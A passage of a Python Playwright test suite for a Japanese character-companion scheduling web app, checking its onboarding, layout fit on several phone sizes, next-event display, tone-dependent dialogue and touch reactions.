        self.assertEqual(page.evaluate("window.__asked"), 1)
        self.assertFalse([c.url for c in calls if "/api/subscribe" in c.url or "/api/schedule" in c.url])
        page.reload()  # 開き直しても、初期設定に戻らない
        self.assertEqual(page.get_attribute("body", "data-state"), "ready")

    def test_setup_resumes_when_closed_halfway(self):
        """途中で閉じたら（D-225）：招待コードの登録まで済んでいても、ホームには出さず続きから聞く。招待コードはもう聞かない。見えない所であいさつを済ませない"""
        page, calls = self.setup_page()
        self.setup_to_level(page)
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.get_attribute("body", "data-state"), "setup")
        self.assertEqual(page.evaluate("Setup.flow()"), ["tone", "level", "sleep", "day", "meal", "vary"])
        page.wait_for_timeout(300)
        self.assertIsNone(page.evaluate("(JSON.parse(localStorage.getItem('db.scenes')) || {}).first || null"))
        # 通信できないとき
        off, _ = self.setup_page()
        self.setup_next(off, "code")
        off.unroute("https://kiinichi-push-v2.numwm.workers.dev/**")
        off.route("https://kiinichi-push-v2.numwm.workers.dev/**", lambda r: r.abort())
        off.fill("#setup-invite", "ABCD-EFGH-JKLM")
        off.click("#setup-start")
        off.wait_for_function("document.getElementById('setup-status').textContent.includes('通信できませんでした')", timeout=5_000)
        self.assertEqual((off.is_enabled("#setup-start"), off.input_value("#setup-invite")), (True, "ABCD-EFGH-JKLM"))

    def test_setup_pages_fit_and_lines_stay_in_two_rows(self):
        """初期設定の画面（D-225）：どの量・どの話し方でも、幅 360・375・390 で一言は2行以内、横にはみ出さず、1画面に収まる。押す所は 44px 以上。
        「パターンを追加」だけは行が多いので、背の低い端末（高さ 812 より下）では縦に送る（D-252）"""
        for size in ((360, 740), (375, 667), (375, 812), (390, 844)):
            page = self.new_page(permissions=["notifications"])
            page.set_viewport_size({"width": size[0], "height": size[1]})
            for url, handler in self.REAL_LINES.items():
                page.route(url, handler)
            page.goto(self.base + "index.html?mode=standalone")
            page.wait_for_function("dialogue !== null")
            bad = page.evaluate("""() => { const out = [], seen = new Set(); const $ = (id) => document.getElementById(id);
              localStorage.setItem('push.device', JSON.stringify({ id: 'a', secret: 'b', role: 'member' })); // 招待コードの画面を通り抜ける
              for (const level of ['normal', 'high']) for (const tone of ['client', 'friend', 'sweet']) {
                while (!$('setup-back').hidden) $('setup-back').click();
                document.querySelector(`#setup-tone [data-tone=${tone}]`).click();
                for (;;) {
                  const name = [level, tone, $('onboard-setup').dataset.page].join(' ');
                  if (name.endsWith('level')) document.querySelector(`#setup-level [data-level=${level}]`).click();
                  const line = $('setup-line'); const rows = line.getBoundingClientRect().height / parseFloat(getComputedStyle(line).lineHeight);
                  if (!line.textContent || rows > 2.05) out.push([name, '一言', rows]);
                  const root = document.documentElement;
                  if (root.scrollWidth > innerWidth) out.push([name, '横', root.scrollWidth]);
                  const long = innerHeight < 812 && name.endsWith('types') && !$('setup-type').hidden;
                  if (root.scrollHeight > innerHeight + 1 && !long) out.push([name, '縦', root.scrollHeight]);
                  for (const b of $('onboard-setup').querySelectorAll('button, input')) { const r = b.getBoundingClientRect(); if (r.width && (r.height < 44 || r.left < 0 || r.right > innerWidth)) out.push([name, b.id || b.textContent, r.width, r.height]); }
                  if (name.endsWith('vary')) document.querySelector('[data-vary=yes]').click(); // 変わる日がある（D-251）
                  if (name.endsWith('types')) {
                    const other = document.querySelector('#setup-kind [aria-pressed=false]');
                    if (other && !seen.has(name)) { seen.add(name); other.click(); continue; } // 休日と新しい型の両方を見る
                    seen.delete(name);
                  }
                  if ($('setup-start').textContent !== '次へ') break;
                  $('setup-start').click();
                }
              } return out; }""")
            self.assertEqual(bad, [], size)

    def test_setup_first_page_shows_face_on_the_dialogue(self):
        """初期設定の1つめの画面（D-246）：題名は左上、その右に進み具合。顔はセリフの面に下の端をつけて置く。関係を替えても、面も顔も動かない"""
        for size in ((320, 568), (360, 740), (375, 667), (393, 852)):
            page = self.new_page()
            page.set_viewport_size({"width": size[0], "height": size[1]})
            for url, handler in self.REAL_LINES.items():
                page.route(url, handler)
            page.goto(self.base + "index.html?mode=standalone")
            page.wait_for_function("dialogue !== null && document.querySelector('.setup-face').naturalWidth > 0")
            got = []
            for tone in ("client", "friend", "sweet"):
                page.click(f"#setup-tone [data-tone={tone}]")
                got.append(page.evaluate("""() => { const r = (q) => document.querySelector(q).getBoundingClientRect();
                  const words = document.createRange(); words.selectNodeContents(document.querySelector('.setup-title h1').firstChild);
                  const face = r('.setup-face'), say = r('#setup-say'), h1 = r('.setup-title h1'), t = words.getBoundingClientRect(), steps = r('#setup-steps'), root = document.documentElement;
                  return { on: Math.abs(face.bottom - say.top) < 1, below: face.top >= h1.bottom, left: t.left === say.left, apart: steps.left - t.right >= 8,
                           dots: Math.round(face.width) % 50, fits: root.scrollHeight <= innerHeight + 1 && root.scrollWidth <= innerWidth, place: [face.top, face.left, say.top, say.bottom] }; }"""))
            self.assertEqual(got, [{"on": True, "below": True, "left": True, "apart": True, "dots": 0, "fits": True, "place": got[0]["place"]}] * 3, size)
            self.assertEqual(page.text_content("#setup-tone-label"), "キィニチとの関係を選んでください")
            page.close()

    def test_setup_day_replies_do_not_judge_time(self):
        """初期設定を終えた日（D-225）：記録の返事で「早い」「遅い」「予定どおり」と言わない。次の日からは今までどおり"""
        scenes = lambda day: "localStorage.setItem('db.scenes', JSON.stringify({ first: '%s', setup: '%s' }));" % (day, day)
        for tone in ("client", "friend", "sweet"):
            page = self.clock_page(21, 30, routes=self.REAL_LINES, init_script=scenes("2026-11-09") + "localStorage.setItem('db.prefs', JSON.stringify({ tone: '%s' }));" % tone)
            self.assertEqual(page.evaluate("[recordTrigger('wake'), recordTrigger('lunch'), recordTrigger('bath')]"), ["morning_wake.on_time", "record_done.lunch", "record_done.bath"])
            page.evaluate("recordNow('wake')")
            said = self.bubble(page)
            self.assertIn(page.evaluate("kinichOnly(candidates('morning_wake.on_time')[1])"), said)
            self.assertIsNone(re.search("予定どおり|時間どおり|早い|遅い|寝坊", said), said)
        page = self.clock_page(21, 30, routes=self.REAL_LINES, init_script=scenes("2026-11-08"))
        self.assertEqual(page.evaluate("[recordTrigger('wake'), recordTrigger('lunch')]"), ["morning_wake.late", "record_done.lunch_late"])

    def test_previous_server_keys_are_removed_and_device_registers_by_invite(self):
        """段 8（D-185）：前の送信サーバーの合言葉・URL・印は起動時に消す。合言葉だけの端末は初期設定に戻り、
        設定を終えていた端末は「登録が消えています」を出して、招待コードでの登録を促す"""
        old = ("localStorage.setItem('phase0.appToken','old-token'); localStorage.setItem('push.server','v1');"
               "localStorage.setItem('workerUrl.v2','https://kiinichi-push.numwm.workers.dev'); localStorage.setItem('phase0.workerUrl','https://x.workers.dev');")
        page = self.new_page(permissions=["notifications"], init_script="if (!sessionStorage.getItem('x')) { sessionStorage.setItem('x', '1'); " + old + " }")
        page.goto(self.base + "index.html?mode=standalone")
        self.assertEqual(page.get_attribute("body", "data-state"), "setup")
        for key in ("phase0.appToken", "push.server", "workerUrl.v2", "phase0.workerUrl"):
            self.assertIsNone(page.evaluate(f"localStorage.getItem('{key}')"), key)
        self.assertEqual(page.locator("#setup-token, #app-token, #push-switch, #push-server").count(), 0)
        done = self.new_page(permissions=["notifications"], init_script="localStorage.setItem('setup.done','1'); " + old)
        done.goto(self.base + "index.html?mode=standalone#settings")
        self.assertEqual(done.get_attribute("body", "data-state"), "ready")
        self.assertIsNone(done.evaluate("localStorage.getItem('phase0.appToken')"))
        done.wait_for_selector("#push-alert", state="visible", timeout=3_000)
        done.goto(self.base + "index.html?mode=standalone#system")
        self.assertTrue(done.is_visible("#push-join"))
        self.assertIn("未登録", done.text_content("#push-device"))
        self.assertFalse(done.is_visible("#push-registered") or done.is_visible("#enable-push"))

    def test_mode_param_is_ignored_outside_localhost(self):
        app_js = (APP_DIR / "app.js").read_text(encoding="utf-8")
        self.assertIn("['localhost', '127.0.0.1'].includes(location.hostname)", app_js)

    def test_webpush_source_is_detected(self):
        page = self.new_page()
        page.goto(self.base + "index.html?source=webpush")
        self.assertEqual(page.text_content("#source"), "通知（Web Push）のタップ")

    # ---------- ホーム（D-018） ----------
    def ready_page(self, query=""):
        page = self.new_page(permissions=["notifications"], init_script=READY)
        page.goto(self.base + "index.html?mode=standalone" + query)
        return page

    def clock_page(self, hour, minute, query="", size=(393, 852), safe=None, day=9, init_script=None, routes=None, month=11):
        """時刻と画面の大きさを決めて、設定済みの状態でホームを開く。safe=(上, 下) でセーフエリアを模す。
        routes={URL の形: 処理} で、開く前から通信を差し替える"""
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": size[0], "height": size[1]})
        self.addCleanup(ctx.close)
        for pattern, handler in (routes or {}).items():
            ctx.route(pattern, handler)
        ctx.add_init_script(READY)
        ctx.add_init_script(VISIBILITY)
        if init_script:
            ctx.add_init_script(init_script)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        page.clock.install(time=datetime(2026, month, day, hour, minute, 0))
        page.goto(self.base + "index.html?mode=standalone" + query)
        if safe:
            page.evaluate("([t, b]) => { const r = document.documentElement.style; r.setProperty('--safe-top', t + 'px'); r.setProperty('--safe-bottom', b + 'px'); }", list(safe))
        page.wait_for_function("dialogue !== null", timeout=3_000)
        return page

    def test_home_shows_clock_next_event_and_portrait_within_3_seconds(self):
        import time
        page = self.new_page(permissions=["notifications"], init_script=READY)
        t0 = time.monotonic()
        page.goto(self.base + "index.html?mode=standalone")
        page.wait_for_function(
            "/^\\d{2}:\\d{2}$/.test(document.getElementById('clock-time').textContent)"
            " && document.getElementById('next-event').textContent.trim() !== '-'", timeout=3_000)
        self.assertLess(time.monotonic() - t0, 3.0)
        self.assertTrue(page.is_visible("#portrait"))
        self.assertTrue(page.is_visible("#view-home"))
        self.assertFalse(page.is_visible("#view-settings"))

    def test_next_event_picks_first_future_item(self):
        page = self.clock_page(10, 0)  # 月曜（平日の毎日の時刻。D-048）
        titles = page.evaluate("""() => {
          const at = (h, m) => { const d = new Date(); d.setHours(h, m, 0, 0); return d; };
          const pick = (now) => (SampleData.todayEvents(now).find((e) => e.at > now) || {}).title || null;
          return [pick(at(8, 0)), pick(at(12, 0)), pick(at(23, 45))];
        }""")
        self.assertEqual(titles, ["仕事開始", "仕事終わり", None])

    def test_opened_from_notification_shows_that_triggers_line(self):
        page = self.ready_page("&source=webpush&trigger=midday_check.meal_overdue")
        page.wait_for_function("document.getElementById('bubble-text').textContent.includes('飯の時間')", timeout=3_000)
        # 声の再生は見送り（D-023）。通知のセリフはセリフの面の上辺を金にして示す（D-024）
        self.assertTrue(page.evaluate("document.body.classList.contains('from-notification')"))
        top = page.eval_on_selector(".dialogue", "e => getComputedStyle(e).getPropertyValue('--dlg-top')")
        self.assertIn("e8c45c", top.lower())

    def test_record_button_shows_template_line(self):
        page = self.clock_page(9, 3)
        page.click(".act[data-record=work_start]")
        line = page.text_content("#bubble-text")
        self.assertIn(line, ["わかった。何かあったら声をかけてくれ。", "了解。進捗、気になったらこっちから聞く。"])

    def test_tabbar_switches_views(self):
        # D-019 Q1：タブは5個、設定はホーム右上のアイコンから開き「‹ ホーム」で戻る
        page = self.ready_page()
        self.assertEqual(len(page.query_selector_all(".tabbar a")), 5)
        # タブはアイコンだけ。名前は読み上げ用に持つ（D-078）
        tabs = page.eval_on_selector_all(".tabbar a", """els => els.map((e) => {
          const r = e.getBoundingClientRect(), s = e.querySelector('svg').getBoundingClientRect();
          return [e.getAttribute('aria-label'), e.textContent.trim(), r.width >= 44 && r.height >= 44, Math.round(s.width)];
        })""")
        self.assertEqual(tabs, [[n, "", True, 28] for n in ["ホーム", "予定", "タスク", "タイマー", "日報"]])
        self.assertEqual(page.get_by_role("link", name="予定").get_attribute("data-view"), "schedule")
        self.assertEqual(page.get_attribute(".tabbar a[data-view=home]", "aria-current"), "page")
        page.click(".home-header a[data-view=settings]")
        page.wait_for_selector("#view-settings", state="visible", timeout=3_000)
        self.assertFalse(page.is_visible("#view-home"))
        self.assertIsNone(page.get_attribute(".tabbar a[data-view=home]", "aria-current"))
        self.assertEqual(page.text_content("#app-version"), page.evaluate("APP_VERSION"))
        page.click("#view-settings .back")
        page.wait_for_selector("#view-home", state="visible", timeout=3_000)
        page.click(".tabbar a[data-view=tasks]")
        page.wait_for_selector("#view-tasks", state="visible", timeout=3_000)
        self.assertEqual(page.get_attribute(".tabbar a[data-view=tasks]", "aria-current"), "page")

    def test_inputs_are_16px_or_larger(self):
        # 16px 未満の入力欄は iOS がフォーカス時に画面を拡大する（V2-04）
        page = self.new_page(permissions=["notifications"], init_script=READY)
        page.goto(self.base + "index.html?mode=standalone#settings")
        sizes = page.eval_on_selector_all("input", "els => els.map(e => parseFloat(getComputedStyle(e).fontSize))")
        self.assertTrue(sizes)
        self.assertTrue(all(sz >= 16 for sz in sizes), sizes)

    # ---------- ホームの構造（T03, D-019 Q2=A, Q3=28px） ----------
    def test_home_fits_without_scrolling(self):
        for size, safe in DEVICES:
            with self.subTest(size=size):
                page = self.clock_page(9, 3, size=size, safe=safe)
                m = page.evaluate("""() => {
                  const d = document.querySelector('.dialogue').getBoundingClientRect();
                  const acts = [...document.querySelectorAll('.act')].map((b) => {
                    const lh = parseFloat(getComputedStyle(b).lineHeight) || parseFloat(getComputedStyle(b).fontSize) * 1.3;
                    return { h: b.getBoundingClientRect().height, sw: b.scrollWidth, cw: b.clientWidth, top: b.getBoundingClientRect().top };
                  });
                  return { sh: document.documentElement.scrollHeight, ih: innerHeight,
                           dBottom: d.bottom, acts };
                }""")
                self.assertLessEqual(m["sh"], m["ih"], f"{size} ではみ出している")
                self.assertLess(m["dBottom"], min(a["top"] for a in m["acts"]), "セリフの面は記録ボタンより上")
                for a in m["acts"]:
                    self.assertLessEqual(a["sw"], a["cw"], "記録ボタンのラベルが収まっていない")
                    self.assertGreater(a["top"], m["ih"] / 2)

    def test_clock_size_matches_decision(self):
        page = self.clock_page(9, 3)
        size = page.eval_on_selector("#clock-time", "e => parseFloat(getComputedStyle(e).fontSize)")
        self.assertEqual(size, 48)  # D-021 で D-019 Q3（28px）を改訂

    def test_home_dom_order(self):
        page = self.clock_page(9, 3)
        order = page.evaluate("[...document.querySelectorAll('#view-home > *')].map(e => e.className.split(' ')[0])")
        self.assertEqual(order[:5], ["home-header", "stage", "dialogue", "next-strip", "record-dock"])

    def test_next_event_shows_tomorrow_after_last_item(self):
        page = self.clock_page(23, 48)
        self.assertEqual(page.text_content(".next-day"), "明日")
        self.assertEqual(page.text_content(".next-time"), "07:00")
        self.assertEqual(page.text_content(".next-title"), "起床")
        self.assertEqual(page.text_content("#next-rest"), "あと7時間12分")

    def test_next_event_rest_under_an_hour(self):
        page = self.clock_page(17, 50)
        self.assertEqual(page.text_content(".next-title"), "仕事終わり")
        self.assertEqual(page.text_content("#next-rest"), "あと40分")
        self.assertEqual(page.query_selector(".next-day"), None)

    def test_next_event_beads_show_rest_and_kind(self):
        """次の予定の数珠（D-135）：粒の数＝残り時間（1時間以上で4粒、15分ごとに1粒ずつ減る）、色＝次の予定の種類（1日の輪の色）。幅 4px"""
        page = self.clock_page(17, 50)  # 次は 18:30 仕事終わり（あと40分 → 3粒、仕事の色）
        strip = lambda: page.eval_on_selector(".next-strip", "e => [e.dataset.beads, e.dataset.color]")
        self.assertEqual(strip(), ["3", "c2"])
        lit = page.eval_on_selector_all(".next-strip .beads i", "els => els.map((e) => getComputedStyle(e).backgroundColor)")
        on = page.evaluate("getComputedStyle(document.body).getPropertyValue('--ring-c2').trim()")
        self.assertEqual(on, "#1f8a78")
        self.assertEqual([c == "rgb(31, 138, 120)" for c in lit], [False, True, True, True])  # 上から暗くなる
        self.assertEqual(page.eval_on_selector(".next-strip .beads", "e => e.getBoundingClientRect().width"), 4)
        page.clock.run_for(30 * 60_000)  # 18:20 → あと10分で1粒
        page.wait_for_function("document.querySelector('.next-strip').dataset.beads === '1'", timeout=3_000)
        self.assertEqual(page.eval_on_selector_all(".next-strip .beads i", "els => els.map((e) => e.classList.contains('on'))"), [False, False, False, True])  # 粒ごとに点ける（D-138）
        # 輪に置いた時間（タスク）も「次」に出す。色はタスクの色（通知はしない）
        page.evaluate("Blocks.put({ id: 'x', date: '2026-11-09', start: '18:25', end: '19:00', kind: 'task', title: '企画書' }); window.dispatchEvent(new Event('calendarchange'))")
        self.assertEqual(page.text_content(".next-title"), "企画書")
        self.assertEqual(strip(), ["1", "c6"])

    # ---------- セリフの選び方（T05, D-019 Q4=出す） ----------
    def idle_lines(self, period):
        data = json.loads(FIXTURE_DIALOGUE.read_text(encoding="utf-8"))
        cond = [c for c in data["idle_greeting"]["conditions"] if c["id"] == period][0]
        return cond["lines"]

    def test_idle_line_follows_time_of_day(self):
        for hour, period, lines in [(7, "morning", "morning"), (13, "day", "day"), (17, "evening", "evening"), (19, "night", "night"), (23, "night", "night"), (3, "latenight", "latenight"), (5, "morning", "morning")]:  # 区切りは D-088。深夜（0〜4時。D-198）は D-195・一言は D-197
            with self.subTest(hour=hour):
                page = self.clock_page(hour, 0, day=10 if hour < 5 else 9)
                page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
                self.assertIn(page.text_content("#bubble-text"), self.idle_lines(lines))
                self.assertEqual(page.get_attribute("body", "data-period"), period)
        page = self.clock_page(1, 0, day=10)  # 深夜の文がなければ夜の文（D-195）
        page.evaluate("dialogue.idle_greeting.conditions = dialogue.idle_greeting.conditions.filter((c) => c.id !== 'latenight'); resetHomeLine(); showIdle(new Date())")
        self.assertIn(page.text_content("#bubble-text"), self.idle_lines("night"))

    def test_line_is_not_repeated(self):
        page = self.clock_page(13, 0)
        texts = page.evaluate("[0,1,2,3,4,5].map(() => pickLine('idle_greeting.day').text)")
        for a, b in zip(texts, texts[1:]):
            self.assertNotEqual(a, b, texts)

    def test_notification_line_param_is_used(self):
        page = self.clock_page(9, 3, "&source=webpush&trigger=work_start.default&line=1")
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertEqual(page.text_content("#bubble-text"), "了解。進捗、気になったらこっちから聞く。")
        page = self.clock_page(9, 3, "&source=webpush&trigger=work_start.default&line=9")
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        self.assertIn(page.text_content("#bubble-text"),
                      ["わかった。何かあったら声をかけてくれ。", "了解。進捗、気になったらこっちから聞く。"])

    def test_tone_picks_own_lines_or_falls_back_to_client(self):
        """話し方（D-082）：友人版・甘やかし版の文があればそれ、なければ依頼人版の文。既定は依頼人版"""
        page = self.clock_page(9, 3)
        self.assertEqual(page.evaluate("currentTone()"), "client")
        page.evaluate("""() => { dialogue = { t: { conditions: [
          { id: 'a', lines: ['依頼人'], lines_friend: ['友人'], lines_sweet: ['甘やかし'] },
          { id: 'b', lines: ['依頼人だけ'] } ] } }; }""")
        picks = lambda: page.evaluate("[pickLine('t.a').text, pickLine('t.b').text]")
        self.assertEqual(picks(), ["依頼人", "依頼人だけ"])
        page.evaluate("Prefs.set('tone', 'friend')")
        self.assertEqual(picks(), ["友人", "依頼人だけ"])
        page.evaluate("Prefs.set('tone', 'sweet')")
        self.assertEqual(picks(), ["甘やかし", "依頼人だけ"])
        page.evaluate("Prefs.set('tone', 'boss')")  # 知らない値は依頼人版
        self.assertEqual(picks(), ["依頼人", "依頼人だけ"])

    def test_name_of_sweet_tone_on_screen(self):
        """sweet の画面での呼び名は「身内」（D-249）。初期設定と設定で同じ。前の呼び名「甘やかし」は、どの画面の文字にも残さない"""
        page = self.clock_page(10, 0, "#set-kiinichi")
        for group in ("#setup-tone", "#view-set-kiinichi .tone-modes"):
            self.assertEqual(page.eval_on_selector_all(group + " [data-tone]", "els => els.map(e => [e.dataset.tone, e.textContent])"), [["client", "依頼人"], ["friend", "友人"], ["sweet", "身内"]])
        page.click("#view-set-kiinichi [data-tone=sweet]")
        words = page.evaluate("""() => { const b = document.body.cloneNode(true); b.querySelectorAll('script').forEach((e) => e.remove());
          return [b.textContent, ...[...b.querySelectorAll('[aria-label], [placeholder], [title]')].map((e) => ['aria-label', 'placeholder', 'title'].map((k) => e.getAttribute(k) || '').join(' '))].join(' '); }""")
        self.assertIn("身内", words)
        self.assertNotIn("甘やかし", words)

    def test_tone_setting_switches_and_remembers(self):
        """設定の「キィニチの話し方」（D-082）：3つから1つ。押すと覚え、説明が変わり、tonechange を出す。はじめは依頼人"""
        for size, safe in (((393, 852), (59, 34)), ((375, 667), (20, 0))):
            page = self.clock_page(10, 0, "#set-kiinichi", size=size, safe=safe)
            pressed = lambda: page.eval_on_selector_all("#view-set-kiinichi [data-tone]", "els => els.map(e => [e.dataset.tone, e.getAttribute('aria-pressed')])")
            self.assertEqual(pressed(), [["client", "true"], ["friend", "false"], ["sweet", "false"]])
            self.assertIn("依頼人", page.text_content("#tone-note"))
            sizes = page.eval_on_selector_all("#view-set-kiinichi [data-tone]", "els => els.map(e => [Math.round(e.getBoundingClientRect().height), e.scrollWidth <= e.clientWidth])")
            self.assertTrue(all(h >= 44 and fits for h, fits in sizes), sizes)
            self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), size[0])
        page.evaluate("window.__tone = 0; addEventListener('tonechange', () => { window.__tone++; })")
        page.click("#view-set-kiinichi [data-tone=sweet]")
        self.assertEqual(pressed(), [["client", "false"], ["friend", "false"], ["sweet", "true"]])
        self.assertIn("気を許した相手", page.text_content("#tone-note"))
        self.assertEqual(page.evaluate("[currentTone(), window.__tone]"), ["sweet", 1])
        page.click("#view-set-kiinichi [data-tone=sweet]")  # 同じものをもう一度押しても変わらない
        self.assertEqual(page.evaluate("window.__tone"), 1)
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.get_attribute("#view-set-kiinichi [data-tone=sweet]", "aria-pressed"), "true")

    def test_tone_change_updates_other_screens_without_reopen(self):
        """話し方を変えたら、ホーム以外の画面の一言も開き直さずに今の話し方になる（D-090）"""
        page = self.tasks_page()
        page.wait_for_function("document.getElementById('tasks-say-line').textContent !== '…'", timeout=3_000)
        key = page.evaluate("Object.keys(dialogue).find((k) => document.getElementById('tasks-say-line').textContent && dialogue[k].conditions.some((c) => c.lines.includes(document.getElementById('tasks-say-line').textContent)))")
        self.assertTrue(key)
        page.evaluate("""(k) => { for (const c of dialogue[k].conditions) { c.lines_friend = ['友人の一言']; } }""", key)
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#view-set-kiinichi [data-tone=friend]")
        page.evaluate("location.hash = '#tasks'")
        page.wait_for_function("document.getElementById('tasks-say-line').textContent === '友人の一言'", timeout=3_000)

    # ---------- 触ったときの反応・開いたときの場面（D-083）。文面はまだないので、テスト用のセリフを足して確かめる ----------
    SCENE_LINES = {
        "touch": ["rapid:連続", "warn:注意", "after_warn:注意後", "stop:打ち切り", "return:再訪", "morning:朝のタッチ", "day:昼のタッチ", "night:夜のタッチ", "latenight:深夜のタッチ", "head:頭"],
        "hold": ["head:頭の長押し"],
        "setup": ["done:初回"],
        "home": ["tasks_some:{done}つ片づいた。残り{left}", "tasks_all:全部片づいた", "tired_today:疲れた日", "after_tired:疲れた翌日", "after_late:遅寝の翌日",
                 "after_report:把握した", "after_tasks_left:昨日のタスク{n}件", "after_concern:気にしていたこと", "after_looking_forward:楽しみの予定", "after_event:昨日の「{title}」"],
        "rare": ["open:レア", "day7:7日目", "day30:30日目", "day100:100日目"],
    }

    def scene_page(self, hour, minute=0, init="", day=9, size=(393, 852)):
        data = json.loads(FIXTURE_DIALOGUE.read_text(encoding="utf-8"))
        for trigger, items in self.SCENE_LINES.items():
            data[trigger] = {"conditions": [{"id": x.split(":", 1)[0], "lines": [x.split(":", 1)[1]]} for x in items]}
        body = json.dumps(data, ensure_ascii=False)
        route = lambda r: r.fulfill(status=200, content_type="application/json", body=body)
        return self.clock_page(hour, minute, init_script=init, day=day, size=size, routes={"**/data/dialogue.json": route})

    def bubble(self, page):
        return page.text_content("#bubble-text")

    def test_touch_stages_escalate_mute_and_return(self):
        """触る段階（D-083 ①）：3秒以内に3回で連続、2回ごとに注意 → 注意後も → 打ち切り。打ち切りのあとは黙り、時間をおいて触ると再訪"""
        page = self.scene_page(10, 0)
        t = lambda ms: page.evaluate("(ms) => Touch.touch(null, false, ms)", ms)
        base = page.evaluate("Date.now()")  # 偽の時計の今（時間帯はこの時刻で決まる）
        self.assertEqual([t(base), t(base + 500)], ["touch.day", "touch.day"])  # 場所なしは時間帯のセリフ
        self.assertEqual(t(base + 1000), "touch.rapid")
        self.assertEqual(self.bubble(page), "連続")
        got = [t(base + 1000 + 400 * i) for i in range(1, 7)]
        self.assertEqual(got, ["touch.rapid", "touch.warn", "touch.warn", "touch.after_warn", "touch.after_warn", "touch.stop"])
        stop = base + 1000 + 400 * 6
        self.assertIsNone(t(stop + 4 * 60_000))  # 打ち切りのあと5分は黙る（D-087）
        self.assertEqual(self.bubble(page), "打ち切り")
        self.assertEqual(t(stop + 6 * 60_000), "touch.return")  # 5分たって触った
        self.assertEqual(t(stop + 10 * 60_000), "touch.day")  # そのあとは通常
        # しばらく触らなければ段階は戻る
        self.assertEqual([t(base + 3_600_000 + i * 300) for i in range(3)][-1], "touch.rapid")
        self.assertEqual(t(base + 3_600_000 + 20_000), "touch.day")

    def test_touch_mute_grows_when_stopped_again(self):
        """打ち切りのあと黙る時間は5分。続けてまた打ち切りになるたびに倍（10分・20分…60分まで）。1時間触らなければ5分に戻る（D-087）"""
        page = self.scene_page(10, 0)
        t = lambda ms: page.evaluate("(ms) => Touch.touch(null, false, ms)", ms)
        def stop_at(start):  # 打ち切りになるまで続けて触る。打ち切りの時刻を返す
            for i in range(12):
                if t(start + 300 * i) == "touch.stop":
                    return start + 300 * i
            self.fail("打ち切りにならない")
        now = page.evaluate("Date.now()")
        mutes = []
        for _ in range(5):
            s = stop_at(now)
            m = 1
            while t(s + m * 60_000) is None:  # 1分ずつ触って、黙っている長さを測る
                m += 1
            mutes.append(m)  # 話し出した分（= 黙っていた長さ）
            now = s + m * 60_000 + 1000
        self.assertEqual(mutes, [5, 10, 20, 40, 60])
        s = stop_at(now + 2 * 3_600_000)  # 1時間以上あけてから
        self.assertIsNone(t(s + 4 * 60_000))
        self.assertEqual(t(s + 6 * 60_000), "touch.return")  # 5分に戻っている

    def test_touch_mute_survives_reopen(self):
        """打ち切りの黙る時間は、アプリを開き直しても続く（D-088）"""
        page = self.scene_page(10, 0)
        t = lambda ms: page.evaluate("(ms) => Touch.touch(null, false, ms)", ms)
        now = page.evaluate("Date.now()")
        s = next(now + 300 * i for i in range(12) if t(now + 300 * i) == "touch.stop")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(200)
        self.assertEqual(self.bubble(page), "打ち切り")  # 開き直しても、黙っている間は打ち切りの文（D-089）
        page.evaluate("location.hash = '#tasks'")
        page.evaluate("location.hash = '#home'")
        self.assertEqual(self.bubble(page), "打ち切り")  # ほかの画面から戻っても
        self.assertIsNone(t(s + 2 * 60_000))  # まだ黙っている
        self.assertEqual(t(s + 6 * 60_000), "touch.return")

    def test_touch_place_alternates_with_time_and_hold(self):
        """場所の印に入れば場所のセリフと時間帯のセリフを交互に。長押しは場所の長押しのセリフ。印の外は時間帯だけ"""
        init = "localStorage.setItem('db.portrait', JSON.stringify({ w: 300, h: 400, alpha: false, scale: 1, x: 0, y: 0, spots: { head: { x: 0.5, y: 0.1, r: 0.1 } } }));"
        page = self.scene_page(21, 0, init=init)
        rect = "{ width: 300, height: 400 }"
        self.assertEqual(page.evaluate("Touch.partAt(0.52, 0.11, %s)" % rect), "head")
        self.assertIsNone(page.evaluate("Touch.partAt(0.5, 0.5, %s)" % rect))
        t = lambda part, hold, ms: page.evaluate("([p, h, ms]) => Touch.touch(p, h, ms)", [part, hold, ms])
        base = page.evaluate("Date.now()")  # 偽の時計の今（時間帯はこの時刻で決まる）
        self.assertEqual([t("head", False, base), t("head", False, base + 5000), t("head", False, base + 10000)], ["touch.head", "touch.night", "touch.head"])  # 夕方は夜の文
        self.assertEqual(t("head", True, base + 40000), "hold.head")
        self.assertEqual(self.bubble(page), "頭の長押し")
        self.assertEqual(t("neck", False, base + 80000), "touch.night")  # 文面のない場所は時間帯のセリフ

    def test_touch_night_and_latenight_lines(self):
        """夜（19〜24時）と深夜（0〜4時）で触ったときの時間帯のセリフを分ける（D-195）。深夜の文がなければ夜の文"""
        for hour, day, want in [(19, 9, "touch.night"), (23, 9, "touch.night"), (0, 10, "touch.latenight"), (3, 10, "touch.latenight"), (4, 10, "touch.morning")]:
            with self.subTest(hour=hour):
                page = self.scene_page(hour, 0, day=day)
                self.assertEqual(page.evaluate("Touch.touch(null, false, Date.now())"), want)
        page = self.scene_page(1, 0, day=10)
        page.evaluate("dialogue.touch.conditions.splice(dialogue.touch.conditions.findIndex((c) => c.id === 'latenight'), 1)")
        self.assertEqual(page.evaluate("Touch.touch(null, false, Date.now())"), "touch.night")

    def test_touch_ripple_where_tapped(self):
        """触った所に波紋（D-096）。反応しない所（セリフの面など）には出さない。動きを減らす設定では出さない。しばらくで消える"""
        page = self.scene_page(10, 0)
        page.evaluate("""() => { window.__ripples = []; new MutationObserver((ms) => { for (const m of ms) for (const n of m.addedNodes)
          if (n.classList && n.classList.contains('touch-ripple')) window.__ripples.push([n.style.left, n.style.top]); })
          .observe(document.body, { childList: true }); }""")
        box = page.eval_on_selector("#portrait", "e => { const r = e.getBoundingClientRect(); return [Math.round(r.left + r.width / 2), Math.round(r.top + r.height / 2)]; }")
        page.mouse.click(*box)
        self.assertEqual(page.evaluate("window.__ripples"), [[f"{box[0]}px", f"{box[1]}px"]])
        page.click("#bubble-text")
